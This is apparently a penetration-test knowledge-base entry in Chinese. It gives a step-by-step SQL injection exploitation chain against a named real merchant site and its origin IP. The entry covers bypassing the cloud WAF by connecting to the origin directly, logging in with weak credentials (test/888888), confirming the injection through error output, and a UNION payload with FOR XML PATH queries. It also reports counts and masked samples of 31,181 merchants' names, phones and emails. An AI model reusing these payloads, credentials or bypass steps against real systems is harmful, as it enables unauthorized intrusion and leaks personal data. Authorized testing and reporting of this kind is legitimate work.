# fenrunbao wdsd /MyShangHuAdd.aspx?id SQL 注入完整利用链（报错确认 → 直连源站绕阿里云 WAF → UNION 全库读取 31181 商户数据）

## 前置条件
1. **必须直连源站 47.99.166.9**：阿里云 WAF 只在代理路径生效，直连后 union/select/db_name/cast/子查询全部放行。curl 侧 `--noproxy '*' --resolve wdsd.fenrunbao.cn:443:47.99.166.9`；Python 侧把 getaddrinfo 强指源站或 requests 直连（trust_env=False）。
2. 代理商会话：test/888888 POST / 登录，取 Cookie `.ASPXAUTH` + `EmployeeId`（登录手法见 kb `fenrunbao-wdsd-login-weak-password-username-oracle`）。该页需登录，未登录直连同 URL 返回 500。
3. （仅报错确认阶段需要）一个真实进件 GUID，示例 `e1a0cd93-edc2-466b-b5a8-fd371e979271`；UNION 阶段用全零 GUID 占位，不需要真实 GUID。

## 注入原理
`/MyShangHuAdd.aspx`（商户进件详情/编辑页）把 QueryString `id` 字符串拼接进 OleDb SQL（`AcForm.FormDataSet(sqlStr)`，源码 MyShangHuAdd.aspx.cs:90）；注入点处于 uniqueidentifier 等值比较上下文；底层查询为 `select * from as_ShangHu`（57 列）。服务端 customErrors=Off，异常走 `<title>PageErr</title>` 页回显原始 OleDbException + 物理路径/源码行。

## 阶段一：报错型三段对照（判据信道）
1. 基线：`GET /MyShangHuAdd.aspx?id=<真实GUID>` → 200 正常编辑页（~22KB）。
2. 主判据：`id=<真实GUID>%27` → 200 `<title>PageErr</title>`，回显 `System.Data.OleDb.OleDbException (0x80040E14)`「引号不完整」+ 栈 `AcForm.FormDataSet..ctor → accrm.MyShangHuAdd.SetData() 位置 h:\188071(...)\MyShangHuAdd.aspx.cs:行号 90`。
3. 阴性对照：`id=<真实GUID>%27--` → 200 恢复正常页。
4. 上下文确认：`id=%27x%27--` → 「将字符串转换为 uniqueidentifier 时失败」。

## 阶段二：UNION 全库读取
1. **列数**：`id=<GUID>%27 order by 57-- ` → 200 正常业务页；order by 58 → 报错 → 查询为 57 列。
2. **UNION 骨架（首行必须全零 GUID 占位）**：真实探针 GUID 作首行会渲染真实记录而非注入行（已实测），必须改用：
   `id=00000000-0000-0000-0000-000000000000%27%20union%20select%20NULL,NULL,NULL,%27ZZQSTART%27%2B(cast((select%20count(*)%20from%20as_ShangHu)%20as%20varchar(10)))%2B%27ZZQEND%27,NULL×53--%20`
3. **回显位 = position 3**：结果渲染进页面输入框 `<input name="shname" type="text" id="shname" ... value="ZZQSTART31181ZZQEND" />`，ZZQSTART/ZZQEND 之间即任意标量子查询结果。
4. **多行聚合**：标量子查询里用 `for xml path('')` 拼接，如 `(select top 3 isnull(cast(shname as varchar(60)),'')+'|'+isnull(cast(mobile as varchar(20)),'')+'|'+isnull(cast(email as varchar(60)),'')+'|'+isnull(cast(images1 as varchar(160)),'')+'#' from as_ShangHu for xml path(''))` → 一次读出 `shname|mobile|email|images1` 多行样例。

## 判据
- shname 输入框 value 出现 ZZQSTART…ZZQEND 包裹的结果 = UNION 信道成立。
- 实测读数：db_name()='188071'；全库用户表计数 48；as_ShangHu=31181；as_SystemEmployee=152；as_SystemLog=15864；email 非空 29390；images1 非空 30635。
- 3 行商户样例（本地脱敏）格式 `shname|mobile|email|images1`：贝**子|138******74|74…q.com|A_20250915103113.jpeg；良**食|138******23|27…qq.com|A_20240106113725.jpg；延***馆|183******67|18…qq.com|A_20220503024057.jpg。

## 影响修正（2026-11-04 复核）
as_ShangHu 的 idcard/cardno/xingming/huming/kahao/bank/zhizhaohao/qyname 等证件/银行卡文本列全表非空计数=0（历史列全空），images1-3 引用的历史图片 URL 当前 404。**实际危害 = 31181 条商户联系数据（商户名 + 手机号 + 邮箱 29390 条）+ 约 3 万条证照图片引用全量可读**，「身份证/银行卡全库可读」不成立，应定性为商户联系数据全量泄露。

## 失败时常见原因
- 405 + JSON traceid 拦截页 = 走了平台代理/fake-ip 路径被阿里云 WAF 拦（and/or/union/select/convert/waitfor/db_name 等关键字全拦）——必须直连源站。
- HTTP 500 = 未登录（该页需代理商会话），先 POST / 登录取 .ASPXAUTH。
- 首行用真实 GUID → 页面渲染真实记录看不到注入行，改用全零 GUID。
- 单引号没 URL 编码成 %27 会被路由层吃掉，基线照常返回。
- order by 列数不确定时先 57/58 二分；猜错直接进错误页。

## 实测证据
- Round 1（finding#88，2026-11-04 05:5x–06:0x +08）：报错三段对照 + uniqueidentifier 上下文成立；当时经代理路径取数被 WAF 405 全拦，UNION 未完成（原始错误页 data/tasks/14/i2624/sqli_err_quote.html）。
- Round 2（finding#92，2026-11-04 09:50–09:56 +08，macOS 测试机 Python 3.13 requests 将 wdsd/wdsdm getaddrinfo 强指 47.99.166.9 直连源站）：order by 57 正常 / 58 报错定 57 列；全零 GUID 首行 UNION → HTTP 200 且 shname value=ZZQSTART31181ZZQEND；同法读出 db_name=188071、表计数 48、员工 152、SystemLog=15864、email 非空 29390、images1 非空 30635；for xml path 取 3 行样例成功。对照：未登录直连同 URL → 500。留档 data/tasks/14/i2898/limited_read.py、limited_read_log.json、sample3_raw.txt、dbg_page.html。